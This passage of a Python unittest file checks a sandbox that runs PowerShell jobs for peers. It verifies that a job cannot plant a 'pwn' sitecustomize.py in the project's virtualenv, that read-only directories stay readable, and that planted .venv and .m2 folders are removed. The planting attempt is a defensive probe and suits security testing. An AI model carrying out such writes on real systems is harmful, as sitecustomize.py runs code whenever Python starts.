                    "$ws = $env:GPU_MCP_WORKSPACE\n"
                    "try { Set-Content -LiteralPath (Join-Path $ws '.venv\\Lib\\site-packages\\sitecustomize.py') -Value 'pwn' -ErrorAction Stop; Write-Output 'LEAK'; exit 2 } "
                    "catch { Write-Output 'VENV_PROTECTED'; exit 0 }\n"
                )
                j = self.sandbox.queue_run('vproj', runtime='shell', code=ps, timeout_seconds=30, peer=self.peer_a)
                w = self.jobs.wait(j['id'], max_wait_seconds=30, peer_id='peer-a')
                self.assertEqual(w['job']['status'], 'succeeded', msg=w)
                self.assertIn('VENV_PROTECTED', w['job']['result']['output_tail'])
                self.assertFalse((vdir / '.venv' / 'Lib' / 'site-packages' / 'sitecustomize.py').exists())

                # P1-2: Toggling vproj to read_only=True STILL reads .venv/pyvenv.cfg without Access Denied!
                self.store.upsert_allowed_dir({
                    'id': 'vproj', 'path': str(vdir), 'allowed_peers': ['peer-a'],
                    'read_only': True, 'allow_scripts': True, 'allow_deps': True,
                })
                ps_ro = "$ws = $env:GPU_MCP_WORKSPACE; Write-Output ('RO_OK:' + (Get-Content -LiteralPath (Join-Path $ws '.venv\\pyvenv.cfg') -Raw).Trim())"
                jro = self.sandbox.queue_run('vproj', runtime='shell', code=ps_ro, timeout_seconds=30, peer=self.peer_a)
                wro = self.jobs.wait(jro['id'], max_wait_seconds=30, peer_id='peer-a')
                self.assertEqual(wro['job']['status'], 'succeeded', msg=wro)
                self.assertIn('RO_OK:', wro['job']['result']['output_tail'])

                # Fake .venv / .m2 planted in a non-venv dir are cleaned up on exit
                nvdir = pathlib.Path(vtmp) / 'novenv'
                nvdir.mkdir()
                self._cleanup_roots.append(nvdir)
                self.store.upsert_allowed_dir({
                    'id': 'novenv', 'path': str(nvdir), 'allowed_peers': ['peer-a'],
                    'read_only': False, 'allow_scripts': True, 'allow_deps': True,
                })
                mk = "New-Item -ItemType Directory -Path (Join-Path $env:GPU_MCP_WORKSPACE '.venv') -Force | Out-Null; New-Item -ItemType Directory -Path (Join-Path $env:GPU_MCP_WORKSPACE '.m2') -Force | Out-Null"
                j2 = self.sandbox.queue_run('novenv', runtime='shell', code=mk, timeout_seconds=30, peer=self.peer_a)
                w2 = self.jobs.wait(j2['id'], max_wait_seconds=30, peer_id='peer-a')
                self.assertEqual(w2['job']['status'], 'succeeded', msg=w2)
                self.assertFalse((nvdir / '.venv').exists())
                self.assertFalse((nvdir / '.m2').exists())


if __name__ == '__main__':
    unittest.main()
